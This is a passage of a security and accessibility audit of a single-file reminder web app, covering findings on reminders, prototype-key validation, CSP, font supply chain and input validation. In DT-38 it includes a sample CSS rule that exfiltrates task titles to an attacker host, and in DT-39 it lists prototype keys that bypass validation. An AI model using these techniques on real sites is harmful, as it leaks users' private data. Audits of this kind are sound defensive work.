**Rewrite note.** The array-inside-the-record model is what forces the cap, and it is the easy thing to port as a `jsonb` column — do not. Normalise: `task_completions(task_id uuid references tasks(id) on delete cascade, day date, completed_at timestamptz default now(), primary key (task_id, day))`, with an RLS policy keyed on the owning task's `user_id`. That removes the cap, removes the insertion-order bug, removes the per-render O(n) `includes` (DT-49), and makes two devices completing different days conflict-free (DT-32). Retention then becomes a deliberate decision (DT-58) rather than an accident of `slice(-60)`. The migration must read the raw stored array, not the capped `body()` projection — because the cap is absent on the read path, a record not written since will still hold its full history.

**Merged from** (2 raw reports): `done` history is truncated to the last 60 entries in insertion order; completion history for repeating tasks is silently truncated at 60 entries, so old days revert to not-done.

---

#### DT-36 — No service worker and no web app manifest: reminders exist only while the tab is open, on an interval the browser will throttle

| | |
|---|---|
| **Severity** | Medium |
| **Category** | ops |
| **Location** | `src/index.html:427` |
| **Status** | CONFIRMED |
| **Rewrite class** | NEW-RISK |

```js
setInterval(tick,15000);
```

**Description.** The entire reminder mechanism is this one interval plus the `visibilitychange` handler at L426. A grep over the file returns nothing for `serviceWorker`, `rel="manifest"`, `new Notification` or `Notification.requestPermission` — the only delivery paths are the in-page toast built in `popup()` (L330–L332) and the Claude-desktop bridge `desk.notification.show` at L328. So the product does literally nothing once the tab is closed, and with no manifest the browser's own install affordance is unavailable too, leaving only the Claude-desktop path (DT-55). The hint text at L306 half-admits this: "Reminders need a time and pop up while the app is open".

**Attack path.** None required.

**Impact.** The core promise of the product — a reminder arrives when a task is due — fails silently under the most ordinary conditions: a closed tab, a slept device, a discarded background tab. With no manifest the browser's own install affordance is also unavailable, so the only route to out-of-tab delivery is the Claude desktop app (DT-55), which most users of a static deployment do not have.

**Correction.** The throttling argument in the original finding runs backwards. Chrome's intensive throttling of hidden tabs is roughly one timer wake per minute, and the delivery window at L320 is `nm>=at&&nm-at<=15` — sixteen minutes wide — so 1/min throttling alone does **not** drop reminders; the wide window is precisely what tolerates it. The real loss modes are (a) the tab being frozen or discarded, or the device sleeping, for longer than the sixteen-minute window, after which the L426 `visibilitychange` catch-up finds `nm-at>15` and silently skips, and (b) the tab being closed at all.

**Remediation.** No mechanism survives a closed tab in a serverless single file, so v1 cannot fix the main failure. It should state the limitation plainly in the UI and repair the catch-up on resume so a missed reminder fires late rather than vanishing.

```js
document.addEventListener('visibilitychange',()=>{if(!document.hidden)tick(true)});
setInterval(()=>tick(false),15000);

function tick(resumed){
  /* … */
  for(const t of dayTasks(today)){
    if(isDone(t,today)||!t.time||t.remind<0)continue;
    const at=mins(t.time)-t.remind,k=`${t.id}|${t.time}|${t.remind}`;
    if(fired.has(k)||nm<at)continue;
    const late=nm-at>15;
    if(late&&!resumed)continue;            // catch up only on an explicit resume
    if(notify(t,late?'Missed reminder':'Reminder')){
      fired.add(k);LSset('dt.fired.'+today,[...fired]);
    }
  }
}
```

**Rewrite note.** The rewrite is the right place to fix this, and it introduces a genuinely new attack surface. Plan: a service worker plus Web Push — `package.json` already carries a `web-push` dependency and a `"keys:vapid": "node scripts/gen-vapid.mjs"` script — with subscriptions in `push_subscriptions(user_id, endpoint, p256dh, auth, created_at)` under RLS, and a scheduled job (pg_cron or a scheduled Edge Function) selecting due occurrences and sending. Handle the new risks deliberately: the VAPID private key lives only in server env and never in a `NEXT_PUBLIC_*` variable; push payloads carry an occurrence id, not task text (DT-56); expired subscriptions return 404/410 and must be pruned; the scheduler needs an idempotency key per occurrence so a retry does not double-send; and `Notification.requestPermission()` must be tied to a real user gesture and re-checked on each load (DT-54). Do not port the sixteen-minute window to the server scheduler as a correctness mechanism — server-side this is an idempotency problem, not a tolerance window.

---

#### DT-39 — `norm()`'s enum guards are bare object-literal lookups, so `Object.prototype` keys pass validation for `cat`, `repeat` and `remind`

| | |
|---|---|
| **Severity** | Medium |
| **Category** | validation |
| **CWE** | CWE-1321: Improperly Controlled Modification of Object Prototype Attributes |
| **Location** | `src/index.html:185` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
cat:CATS[d.cat]?d.cat:'work',remind:REM[d.remind]!=null?+d.remind:-1,repeat:REP[d.repeat]?d.repeat:'once'
```

**Description.** All three guards are truthiness or null tests on a plain object index, which resolves inherited properties — so they behave like `in`, not like a whitelist. `CATS` (L171) and `REP` (L174) are object literals, and `REM` is built by `Object.fromEntries(REML)` (L173), which also inherits from `Object.prototype`; `constructor`, `__proto__`, `toString`, `valueOf`, `hasOwnProperty`, `isPrototypeOf`, `toLocaleString` and `propertyIsEnumerable` all pass every one of the three, and the chosen key is then stored. `cat` and `repeat` are interpolated **unescaped** into HTML at four sinks — L280 carries both `title="${REP[t.repeat]}"` and `<span class="chip">${CATS[t.cat]}</span>`, L291 carries `<span class="chip">${CATS[t.cat]}</span>`, L293 carries `<dd>${REP[t.repeat]}</dd>` — while the adjacent `esc(REM[t.remind])` on L280 and L293 *is* escaped, so the inconsistency is real. With a laundered key those sinks render engine-internal text such as `function Object() { [native code] }`, which contains no quotes or angle brackets: fragility, not live XSS today. The `remind` path is worse. `REM['constructor']!=null` is true, so the guard passes, and `+'constructor'` is `NaN` — then `t.remind<0` is false so the skip at L318 does not trigger, `at=mins(t.time)-NaN` is `NaN`, `nm>=NaN` is false, and the reminder silently never fires; `t.remind>=0` is false at L280 so the bell icon is hidden, and `REM[NaN]` is `undefined` so L293 renders an empty Reminder cell.

**Attack path.** Requires a crafted record in the account store or in `localStorage` — same-origin script execution, or a hostile document already in the user's own collection. The form's `<select>` elements at L304 cannot produce these keys.

**Impact.** Durable corruption of a task's category, recurrence and reminder through the store, with the reminder permanently dead and nothing in the UI to indicate it — exactly the failure a reminder app must not have. Plus four unescaped HTML sinks whose only protection is that the laundered values happen not to be strings; a polluted `Object.prototype` holding a string value turns them into real injection.

**Correction.** One durability caveat: a `NaN` `remind` does not survive a write. `body()` (L211) feeds JSON serialisation, where `NaN` becomes `null`, and `norm()` then maps it back to `-1` ("Off"). The silently-dead reminder therefore persists only until the user re-saves that task; the app does not re-create the state itself.

**Remediation.** Use genuine membership tests for all three, and escape the two laundered values at every interpolation regardless.

```js
const REMM=new Map(REML);                       // numeric keys, no prototype chain
cat:Object.hasOwn(CATS,d.cat)?d.cat:'work',
remind:REMM.has(+d.remind)?+d.remind:-1,
repeat:Object.hasOwn(REP,d.repeat)?d.repeat:'once',
```

`Object.hasOwn` alone is not enough for `remind`: `Object.fromEntries` also yields a prototype-backed object, so the `Map` — or an explicit `Number.isFinite(+d.remind)` test — is what closes the `NaN` path. Then at L280, L291 and L293 replace `${CATS[t.cat]}` with `${esc(CATS[t.cat]??'')}` and `${REP[t.repeat]}` with `${esc(REP[t.repeat]??'')}`.

**Rewrite note.** The unescaped-HTML half is obviated by JSX auto-escaping; the validation half is not, because a hand-rolled `if (CATEGORIES[value])` check in TypeScript has the identical hole. Validate with `z.enum([...])`, which compares against a value list rather than performing a property lookup, or with a `Set`, and back it with a Postgres `enum` type or a `CHECK` constraint on `tasks.category` and `tasks.repeat` so an out-of-band value cannot be stored at all even if the client is bypassed. Model the reminder offset as a nullable `integer` with `CHECK (remind_minutes in (0,5,10,15,30,60))` rather than as a lookup key. Note that `no-prototype-builtins` does not flag `CATS[x]` indexing, so lint will not catch a regression here — the schema and the constraint are the real guard.

**Merged from** (4 raw reports): prototype-permeable whitelists in `norm()` launder attacker-chosen keys into four unescaped HTML sinks; `norm()`'s whitelist checks use bare object-literal indexing; prototype-inherited keys defeat the `CATS` / `REP` whitelists; `REM[d.remind]!=null` admits prototype keys and `+d.remind` turns them into `NaN`.

---

---

### LOW

---

#### DT-13 — Reminder and repeat indicators are carried only by a `title` attribute on a generic `<span>`

| | |
|---|---|
| **Severity** | Low |
| **Category** | a11y |
| **WCAG** | 1.1.1 Non-text Content (A); 1.3.1 Info and Relationships (A) |
| **Location** | `src/index.html:280` |
| **Status** | DISPUTED |
| **Rewrite class** | CARRIES |

```js
${t.remind>=0&&t.time?`<span title="Reminder: ${esc(REM[t.remind])}">${I.bell}</span>`:''}${t.repeat!=='once'?`<span title="${REP[t.repeat]}">${I.rep}</span>`:''}
```

**Description.** Every icon comes from `sv()` at L175, which hardcodes `aria-hidden="true"`, so the bell and repeat glyphs contribute no text. The only textual carrier is a `title` attribute on a wrapping `<span>` that has no text content — role `generic`, which is not name-from-author, so `title` is not reliably exposed as an accessible name. L104 also sets `.mt{display:none}` below 600px, removing the block entirely on mobile.

**Impact.** Screen-reader and mobile users lose the at-a-glance row-level signal that a task has a reminder or repeats, and have to open the task to find out.

**Correction.** The information itself is not lost. Selecting a task renders both values as real text in the details panel at L293 (`<dt>Reminder</dt><dd>…</dd>`, `<dt>Repeats</dt><dd>…</dd>`) inside a properly structured `<dl class="meta">`, at every breakpoint. This is a list-scanning parity defect, not an information-availability failure.

**Remediation.** Emit visually-hidden text alongside each icon instead of relying on `title` — `<span class="sr-only">Reminder 10 minutes before</span>`. If row-level parity on mobile is wanted, make `.mt` `sr-only` below 600px rather than `display:none`; otherwise the panel already satisfies 1.1.1.

**Rewrite note.** Standardise on an `<Icon label=…>` component that emits `aria-hidden` on the SVG plus a visually-hidden text node, and never express state through a `title` attribute — most icon libraries default to exactly the pattern this finding describes.

---

#### DT-15 — Toast container is `aria-live="assertive"` and reminder alerts hold interactive controls

| | |
|---|---|
| **Severity** | Low |
| **Category** | a11y |
| **WCAG** | 4.1.3 Status Messages (AA) |
| **Location** | `src/index.html:159` |
| **Status** | DISPUTED |
| **Rewrite class** | CARRIES |

```js
<div id="toasts" aria-live="assertive"></div>
```

**Description.** The container is unconditionally assertive. Reminder toasts built by `popup()` additionally set `role="alert"` on the inserted node (L331) and put Done / Snooze / Dismiss buttons inside it (L332). An alert region is announced without focus moving into it, so assistive tech reads the controls out but gives the user no obvious way to reach them. Confirmation toasts are nested live regions too: `flash()` at L339 sets `role="status"` on a node inside an assertive parent, leaving politeness resolution ambiguous.

**Impact.** Reminder actions are announced but awkward to reach by keyboard or screen reader, and routine confirmations may be escalated to assertive by the container.

**Correction.** Two sub-claims in the original write-up do not hold. Confirmations are not `role="alert"` — `flash()` (L339) uses `role="status"`. And reminder toasts never auto-dismiss: the 3.8-second timer is inside `flash()` only; `popup()` sets no timer, and a reminder disappears only via its own click handler or the `while(box.children.length>3)box.lastChild.remove()` cap at L337. WCAG 2.2.1 Timing Adjustable is therefore not engaged.

**Remediation.** Make the container `aria-live="polite"` and let individual nodes escalate; give reminder toasts `role="alertdialog"` or a focusable non-alert surface; and make the 3-item cap evict only toasts with no unactioned controls.

**Rewrite note.** Configure two regions — polite and ephemeral for confirmations, and a persistent, focusable reminder surface that does not auto-dismiss and is reachable by keyboard. Reminders should also go out as real Web Push notifications so the in-page toast is not the sole delivery channel.

---

#### DT-17 — Stale `refocus` flag moves focus on a later, unrelated render

| | |
|---|---|
| **Severity** | Low |
| **Category** | a11y |
| **WCAG** | 2.4.3 Focus Order (A) |
| **Location** | `src/index.html:399` |
| **Status** | DISPUTED |
| **Rewrite class** | CARRIES |

```js
  if(e.target.closest('[data-act=toggle]')){refocus=id;return toggle(id)}
```

**Description.** `refocus` is set before `toggle()` runs. `toggle()` (L238) bails at `if(!canEdit())return flash(…)` when mode is `loading` or `offline` and never renders, so the consumer at L284 never runs and the flag survives. Whichever render happens next — including the unconditional minute tick at L324 — then applies it and focuses that task's Done button.

**Impact.** Focus can land somewhere the user did not ask for: on the previously-clicked task's Done button after they interact with a different task, or with no user action at all on the minute tick.

**Correction.** The common case is benign, not harmful. In Chromium and Gecko, clicking a `<button>` focuses it, so after a blocked toggle focus is already on that `.chk`; the later render destroys the node and the stale flag restores focus to its replacement. The two genuinely wrong cases are (a) the user interacts with a different task first, so L400's render consumes the stale flag and pulls focus back to the earlier task, and (b) WebKit, where clicking a button does not focus it, so the L324 minute tick relocates focus unprompted. The "up to a minute" window is also the exception — in `loading` mode the pending `onSnapshot` render (L231) usually fires within milliseconds.

**Remediation.** Set `refocus` inside `toggle()`, after the `canEdit()` gate, so it is only ever set on a path that will render. The clear-on-render half is already correct: `refocus=null` at L284 sits outside the `if(el)` guard.

**Rewrite note.** Tie focus restoration to the specific state transition that caused it — a `useEffect` keyed on the toggled id from the mutation's `onSuccess` — rather than a module-level pending-focus variable an unrelated re-render can observe.

---

#### DT-19 — Tenant collection path is built by unvalidated concatenation of a host-supplied `uid`

| | |
|---|---|
| **Severity** | Low |
| **Category** | authz |
| **CWE** | CWE-639: Authorization Bypass Through User-Controlled Key |
| **Location** | `src/index.html:225` |
| **Status** | DISPUTED |
| **Rewrite class** | NEW-RISK |

```js
  if(db&&uid){try{col=db.collection('data/users/'+uid)}catch(e){col=null}}
```

**Description.** `uid` comes from `await user.id().catch(()=>null)` at L224 and is checked only for truthiness before being spliced into a collection path. No type, length, charset or path-separator check. A `uid` containing `/` would change the segment count and address a different collection, and nothing here would notice.

**Impact.** No live exposure. If a malformed uid ever arrived, the app would silently read and write the wrong path rather than failing loudly.

**Correction.** This is hygiene, not an authorization bypass. `uid` is not attacker-supplied: it is returned by the host identity capability obtained via `window.claude.use('user')` (L216/L222), the same trust domain that enforces access on the collection. Isolation is enforced host-side, so "the entire tenant boundary is this one concatenation" is wrong and CWE-639 does not really fit — the key is not user-controlled. There is no page-level path to controlling `uid` without already controlling the page.

**Remediation.** A shape check (`/^[A-Za-z0-9_-]{1,128}$/`) before building the path is cheap but close to theatre. The part that matters: treat the client-built path as a convenience, never as the isolation mechanism.

**Rewrite note.** Supabase replaces the client-built string with Postgres RLS, which is strictly better only if actually written: enable RLS on every table, `using (auth.uid() = user_id)` plus a matching `with check` on insert/update, set `user_id` via `default auth.uid()` rather than trusting the client, keep the service-role key out of the browser, and add a test that signs in as user A and asserts a select/update against user B's row returns zero rows — RLS gaps are silent by construction.

---

#### DT-22 — Unguarded `desk.app.dock.setBadge` throws out of `render()`

| | |
|---|---|
| **Severity** | Low |
| **Category** | availability |
| **CWE** | CWE-248: Uncaught Exception |
| **Location** | `src/index.html:383` |
| **Status** | DISPUTED |
| **Rewrite class** | OBVIATED |

```js
  desk.app.dock.setBadge(left.length?String(left.length):'').catch(()=>{});
```

**Description.** `syncDesktop()` (L379) guards only `if(!desk||!desk.notification)return`, then L383 dereferences a different capability chain, `desk.app.dock`, bare — no try, no optional chaining, and `.catch()` assumes a promise comes back. The author treated `desk.app` as optional elsewhere: the identical access at L358 is `try{desk.app.dock.setIcon(icon(256)).catch(()=>{})}catch(e){}`. `syncDesktop()` is the last statement of `render()` (L285) and `render()` has no try/catch, so on a host exposing `notification` without `app`, the TypeError escapes.

**Impact.** The statements a caller sequences after `render()` are lost — `save()` at L256 is `render();tick();flash(…)`, so the confirmation toast and the immediate reminder tick never run, and `del()` loses its toast.

**Correction.** The original "complete, silent loss of function" is wrong. `render()` writes `#list`.innerHTML at L281 and calls `renderPanel()` before `syncDesktop()`, so the list and panel do update. `tick()` runs its whole reminder loop before its own `render()` at L324, and a throw inside a `setInterval` callback does not cancel the interval, so reminders keep firing. L381's `if(sig===lastSig)return` also means it only throws when the signature changes. The trigger is hypothetical: it needs a host with `desk.notification` but no `desk.app`. This is a defensive-coding gap, not an availability failure.

**Remediation.** Guard it the way L358 does and wrap the whole `syncDesktop()` body so a host-capability failure cannot reach `render()`. Note that optional call returns `undefined` when absent, so the `.catch` needs guarding too. The same applies to the unguarded `icon(36,true)` / `desk.tray.set` at L384-387.

```js
try{ desk.app?.dock?.setBadge?.(left.length?String(left.length):'')?.catch?.(()=>{}) }catch(e){}
```

**Rewrite note.** The Electron dock surface disappears with the Next.js rewrite, so this call goes away. Still needs deliberate work: feature-detect the replacements (`'serviceWorker' in navigator`, `'PushManager' in window`) and keep all of it behind an error boundary and outside the render path.

**Merged from** (3 raw reports): `dos: Unguarded desk.app.dock.setBadge in syncDesktop throws out of render()`; `ops: syncDesktop() calls desk.app.dock.setBadge without the try guard its sibling setIcon call has`; `correctness: desk.app.dock.setBadge and icon(36,true) run unguarded inside render()`.

---

#### DT-23 — Reminder fan-out is uncapped and re-serialises the fired ledger inside the loop

| | |
|---|---|
| **Severity** | Low |
| **Category** | availability |
| **CWE** | CWE-770: Allocation of Resources Without Limits or Throttling |
| **Location** | `src/index.html:320` |
| **Status** | DISPUTED |
| **Rewrite class** | CARRIES |

```js
    if(nm>=at&&nm-at<=15&&!fired.has(k)){fired.add(k);LSset('dt.fired.'+today,[...fired]);notify(t)}
```

**Description.** The loop at L317-321 has no per-tick cap and no rate limit. Every task whose reminder minute falls in the 16-minute window and is not already in `fired` calls `notify()` (L327), which unconditionally runs `popup(t,kind);chime();` and, when permission is granted, `desk.notification.show`. Separately, `LSset('dt.fired.'+today,[...fired])` sits inside the loop: each fire spreads the whole Set, JSON-stringifies it and does a synchronous `setItem`, so F fires in one tick write 1+2+…+F entries — O(F²) bytes.

**Impact.** A few dozen tasks sharing a reminder window produce overlapping chimes, a burst of OS notifications, and N assertive screen-reader announcements. Once the serialised ledger passes the ~5MB localStorage quota, `LSset`'s `catch(e){}` at L170 swallows the error and the delivery ledger silently stops persisting, so reminders re-fire on reload.

**Correction.** Two parts of the original impact are refuted. DOM toasts are bounded — L338 caps the stack at 3 via `while(box.children.length>3)box.lastChild.remove()` — so there is no toast flood, though the N assertive announcements still happen. And "hundreds of megabytes of synchronous I/O" is unreachable: localStorage is quota-bounded, so the O(F²) growth terminates in a swallowed write failure rather than a freeze. The durability loss is the more interesting consequence.

**Remediation.** Hoist the `LSset` out of the loop and write the ledger once after it — that, not performance, is what stops the ledger silently failing to persist. Cap deliveries per tick and coalesce the remainder into one "N more reminders due" summary, reconciling that number with the existing 3-toast cap in `popup()` so the two limits do not disagree. Rate-limit the chime to one per tick.

**Rewrite note.** Deliver server-side (pg_cron or an Edge Function) with a per-user rate limit, coalesce multiple due occurrences into a single Web Push payload, and mark delivery in one batched UPDATE rather than one write per item.

**Merged from** (3 raw reports): `dos: Uncapped reminder burst: one tick() can fire N simultaneous OS notifications, N audio chimes and N assertive screen-reader alerts`; `dos: tick() issues one unrated desk.notification.show plus one chime() per due task`; `dos: The fired Set is re-serialised to localStorage inside the fire loop, making a reminder burst O(F^2) in bytes written`.

---

#### DT-28 — Editing a task's time or reminder re-fires an already-delivered reminder

| | |
|---|---|
| **Severity** | Low |
| **Category** | correctness |
| **CWE** | CWE-682: Incorrect Calculation |
| **Location** | `src/index.html:319` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
    const at=mins(t.time)-t.remind,k=`${t.id}|${t.time}|${t.remind}`;
```

**Description.** The de-duplication key embeds the two mutable fields `time` and `remind`, so editing either mints a key absent from `fired` and the already-delivered reminder is no longer suppressed. `save()` mutates the live task in place at L254 and calls `tick()` on the same turn (L256), so if the recomputed `at` falls inside L320's `nm>=at&&nm-at<=15` band the reminder fires again immediately, OS notification included. Concretely: a 09:00 task with a 10-minute lead fires at 08:50; nudging the time to 09:06 at 08:56 gives `at=08:56`, `nm-at=0`, and it fires again.

**Impact.** Spurious duplicate reminders from ordinary edits, which trains the user to ignore the reminder channel.

**Correction.** The window is narrower than "very often". Re-firing requires the *new* reminder minute to have just passed; moving a task to a later slot, or any edit whose new lead is still in the future, fires nothing, and edits to title, details, category, date or repeat do not change the key at all.

**Remediation.** Key the ledger on occurrence identity (task id + occurrence date), not on mutable content. Keep the legitimate re-arm: when an edit moves the due instant into the future, re-arming is what the user wants, so the fix must not suppress that.

**Rewrite note.** Model delivery as a `reminder_deliveries(task_id, occurrence_date, due_at, delivered_at)` row with a unique constraint on `(task_id, occurrence_date)`; carry `due_at` on the occurrence so an edit that moves a task to another day can be distinguished from a new occurrence.

---

#### DT-29 — Saving a weekday-repeating task with a weekend start date lands on an empty day

| | |
|---|---|
| **Severity** | Low |
| **Category** | correctness |
| **CWE** | CWE-682: Incorrect Calculation |
| **Location** | `src/index.html:255` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
  if(v.repeat==='once')view=v.date;else if(!onDay({...v},view))view=v.date;
```

**Description.** L255 reacts to "this task does not occur on the day I am looking at" by jumping `view` to the task's start date, without checking that the task occurs on that date either. `onDay()` (L186) requires `fromYmd(day).getDay()%6!==0` for `weekdays`, and `getDay()` is 0 on Sunday and 6 on Saturday — both excluded. A weekdays task started on a weekend therefore does not render on its own start date, so `dayTasks(view)` filters it out and the list shows the empty state.

**Impact.** The day the user is shown contradicts the task they just saved; re-creating it produces duplicates, and a completion marked from the wrong day is recorded against that day.

**Correction.** The user is not entirely blind: `save()` sets `sel` (L253/254) and `renderPanel()` displays the saved task's title, time and repeat, and L256 flashes "Saved." The defect is the contradiction between the panel and the empty list, not total silence. This is the only repeat rule affected — `daily` and `once` always satisfy `onDay` on `v.date`.

**Remediation.** Jump to the first date on or after the start date on which the task actually occurs, computed from the repeat rule. A cheaper interim fix: leave `view` alone and tell the user which day the task first occurs on instead of navigating silently.

**Rewrite note.** Implement one `firstOccurrenceOnOrAfter(rule, date)` helper (or adopt rrule) shared by the view-jump and the occurrence generator — the `getDay()%6!==0` rule is duplicated across L186, L188, L317 and L381 today and will drift otherwise. Unit-test weekdays-starting-Saturday, weekdays-starting-Sunday, and a next occurrence that crosses a month boundary.

---

#### DT-33 — The edit path uses `Object.assign()` and bypasses `norm()`

| | |
|---|---|
| **Severity** | Low |
| **Category** | data-integrity |
| **CWE** | CWE-20: Improper Input Validation |
| **Location** | `src/index.html:254` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
  else{const t=tasks.find(x=>x.id===editing.id);if(t){Object.assign(t,v);persist(t)}sel=editing.id}
```

**Description.** The create branch at L253 routes form values through `norm(newId(),{...v,…})`; the edit branch merges them straight onto the live task and persists. The form is `novalidate` (L300), and `type="time"`/`type="date"` inputs degrade to free text on non-supporting user agents, so an edited `time` or `date` can reach the store in a shape `norm()` would have rejected. `v.date` is also assigned to the global `view` at L255 unvalidated and consumed by `fromYmd(view)` on every render (L264-265). Not a prototype-pollution sink — every key in `v` is a literal.

**Impact.** Two write paths with different validation, so a malformed value can enter the authoritative store and be reinterpreted later (DT-31) or render as a ghost (DT-40).

**Correction.** Reachability is narrower than "can reach the store" implies. Every load path re-normalises — L220, L228 and L234 all map through `norm()` — so a malformed value written here survives only the current session and is scrubbed on reload. Native `type=time`/`type=date` support on every current browser returns `''` or a well-formed value, so the practical trigger is a legacy or non-conforming UA. An invalid `view` also does not throw: `fromYmd('garbage')` yields an Invalid Date, so the header degrades to "Invalid Date" rather than crashing.

**Remediation.** Route both branches through the same validator, and validate `v.date` before assigning it to `view`.

```js
Object.assign(t, norm(t.id, {...t, ...v}));
```

**Rewrite note.** Define one zod schema per entity used as the single parse point for create and update (`schema.partial()` for patches), on the client and again in the route handler, backed by Postgres CHECK constraints and real `date`/`time` column types so a malformed value cannot be stored at all.

**Merged from** (1 raw report): `validation-bypass: Object.assign(t,v) on the edit path bypasses norm() entirely`.

---

#### DT-35 — No Content-Security-Policy ships with the page; the only policy is a localhost dev-server header

| | |
|---|---|
| **Severity** | Low |
| **Category** | headers |
| **CWE** | CWE-1021: Improper Restriction of Rendered UI Layers or Frames |
| **Location** | `src/index.html:3` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
<head>
```

**Description.** No `<meta http-equiv="Content-Security-Policy">` exists anywhere in the file, and the repo has no `_headers`, `netlify.toml` or `vercel.json`. A well-constructed policy does exist, but only in `scripts/serve.mjs` (~L40-68), emitted by a `node:http` dev server bound to 127.0.0.1 — a deployed static copy or an Artifacts-hosted page receives none of it. That server's `strict` profile is also unreachable by design: `require-trusted-types-for 'script'` would break the `innerHTML` assignments at L277, L281, L289, L291, L300, L332 and L376, and `style-src 'self'` is blocked by the inline style attribute on `<main>` at L80 (`style="padding-top:clamp(18px,2.6vw,32px)"`), which no hash or nonce can authorise.

**Impact.** No runtime containment for script or style injection and no origin pin on the one third-party resource the page loads, so a single escaping regression would become full origin compromise. The project's own `serve:strict` target can never pass, so the policy is never exercised.

**Correction.** Defence-in-depth only, with no live exposure: every `innerHTML` interpolation of user data goes through `esc()` (L280-281, L291-294, L300-307, L332), and the unescaped interpolations are constant lookups (`CATS`/`REP`/`REM`) whose keys `norm()` validates at L185. The CWE is also mis-assigned — CWE-1021 is clickjacking/UI-layer restriction; a missing CSP is CWE-693 (Protection Mechanism Failure).

**Remediation.** Serve a real CSP from the deployment (or at minimum a `<meta>` CSP), pin `style-src` to the font origin, and move the `<main>` padding into the existing stylesheet so a hash- or nonce-based `style-src` becomes reachable.

**Rewrite note.** A default Next.js app ships no CSP either. Set headers in `next.config` or middleware with a nonce-based `script-src`, `style-src 'self' 'nonce-…'`, `connect-src` limited to the Supabase project URL and its wss endpoint, `img-src 'self' data:`, `default-src 'none'` and `frame-ancestors 'none'`; avoid `dangerouslySetInnerHTML` so Trusted Types stays reachable, and roll out report-only before enforcing.

**Merged from** (4 raw reports): `headers: Shipped page carries no Content-Security-Policy`; `ops: Security headers exist only inside the dev server`; `headers: The inline style attribute on <main> is the single blocker preventing a hash- or nonce-based style-src`; `ops: The strict CSP in serve.mjs can never be adopted`.

---

#### DT-38 — Third-party Google Fonts stylesheet can inject CSS that exfiltrates task titles

| | |
|---|---|
| **Severity** | Low |
| **Category** | supply-chain |
| **CWE** | CWE-1357: Reliance on Insufficiently Trustworthy Component |
| **Location** | `src/index.html:10` |
| **Status** | DISPUTED |
| **Rewrite class** | OBVIATED |

```js
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&family=Space+Grotesk:wght@500;700&display=swap" rel="stylesheet">
```

**Description.** This grants `fonts.googleapis.com` unconditional authority to inject CSS into the document, with no integrity pin and (per DT-35) no policy constraining where that CSS may fetch from. CSS cannot execute script, but the page puts user data into HTML attributes that attribute-selector exfiltration can read.

**Attack path.** An attacker controlling or coercing the font CDN serves a substituted stylesheet using prefix-walking rules — `[aria-label^="Done: a"]{background:url(https://attacker/a)}` — against the task titles embedded at L280. No script execution and no user-visible symptom.

**Impact.** Silent disclosure of the visible day plan to an attacker-chosen host, conditional on a CDN compromise. Low likelihood, trivially avoidable.

**Correction.** The original named the wrong attributes. `data-id="${esc(t.id)}"` holds an opaque id (a Firestore doc id or `'t'+Date.now().toString(36)+…` from L215) with no user content worth leaking. And `value="${esc(e.title)}"` at L301 is an HTML attribute: as the user types, the browser updates the `value` IDL property while the attribute stays put, so CSS cannot observe typed text — the "leaks typed titles character by character" claim is false. The genuinely exfiltratable attribute is `aria-label="Done: ${esc(t.title)}"` on the `.chk` button at L280, which carries every visible task title verbatim. The form's `value` is also readable, but only as it stood when `showForm()` rendered.

**Remediation.** Self-host the two font families and drop the third-party origin. A `style-src` allowlist is not a substitute — allowlisting `fonts.googleapis.com` does nothing against a compromised `fonts.googleapis.com`; CSP helps on the egress side (`connect-src`/`img-src`/`font-src`). SRI is not viable here either: the CSS2 endpoint varies its response by User-Agent, so a pinned hash would break a subset of browsers.

**Rewrite note.** `next/font/google` downloads and self-hosts the font files at build time with no runtime request to Google, removing this finding and the SRI question. Do not reintroduce a font-CDN `<link>`, and keep `style-src` free of third-party origins so a future one requires a deliberate CSP change.

**Merged from** (1 raw report): `supply-chain: Prior scan's missing-sri findings are not actionable (folded into remediation)`.

---

#### DT-40 — `norm()` regex-validates `time` but stores the raw value, so an array passes and the task becomes an invisible ghost

| | |
|---|---|
| **Severity** | Low |
| **Category** | validation |
| **CWE** | CWE-1287: Improper Validation of Specified Type of Input |
| **Location** | `src/index.html:185` |
| **Status** | DISPUTED |
| **Rewrite class** | CARRIES |

```js
time:/^\d\d:\d\d$/.test(d.time)?d.time:''
```

**Description.** `RegExp.prototype.test` coerces its argument to a string, but the ternary stores `d.time` — the original value. `/^\d\d:\d\d$/.test(['12:30'])` is true, so a one-element array is stored as an array. `mins()` (L188) then calls `.slice` on it, `+['12:30']` is NaN, and every group predicate at L279 (`mins(t.time)<720`, `>=720&&<1020`, `>=1020`, `!t.time`) is false for a truthy array — so the task matches no group and is never emitted as a row, while `dayTasks()` still counts it in the totals and the progress bar. The reminder never fires either: L318's `!t.time` is false but `nm>=at` is NaN-false. The regexes also accept semantically invalid strings — `"99:99"` scores 6039 in `mins()` so it sorts last, and `hm()` renders it as "3:99 pm".

**Impact.** A crafted or damaged record counts toward the day's totals and progress bar but can never be seen, clicked or completed, and its reminder silently never fires.

**Correction.** The crash claim is wrong. An array `date` does not throw out of `render()`: `fromYmd` is never applied to `t.date` — L186 passes `day`, L264-265 pass `view`/`today`. For `repeat:'once'` an array date just never matches `t.date===day`; for daily/weekdays `t.date<=day` string-coerces and the task is included. The `"9999-13-45"` case rolls over to a valid Date rather than yielding Invalid Date, so it never produces NaN. Reachability is also limited: no UI path can produce a non-string because form values are always strings, so this requires a hand-crafted record in localStorage or the account store — an attacker who already has devtools or script access on the origin, or write access to the collection.

**Remediation.** Coerce before testing and store the coerced value, and validate semantics (hours 0-23, minutes 0-59, a real calendar date) as well as the digit pattern.

```js
const time=String(d.time??''); … time:/^\d\d:\d\d$/.test(time)?time:''
```

**Rewrite note.** `z.string().regex(...)` has the same trap when the input is typed `any` from a JSON payload — parse with `z.string()` first so a non-string fails rather than coercing. Better: use Postgres `time` and `date` column types, which reject both the array case and `99:99`, and derive the TypeScript types from the generated schema.

**Merged from** (2 raw reports): `correctness: norm() validates t.time/t.date with a stringifying regex but stores the RAW value`; `type-confusion: norm() stores the raw time/date value after a regex test that only coerces`.

---

---

#### DT-41 — `chain()` indexes a bare object by task id, so an id named `constructor` throws out of save/toggle/delete

| | |
|---|---|
| **Severity** | Low |
| **Category** | validation |
| **CWE** | CWE-913: Improper Control of Dynamically-Managed Code Resources |
| **Location** | `src/index.html:213` |
| **Status** | CONFIRMED |
| **Rewrite class** | OBVIATED |

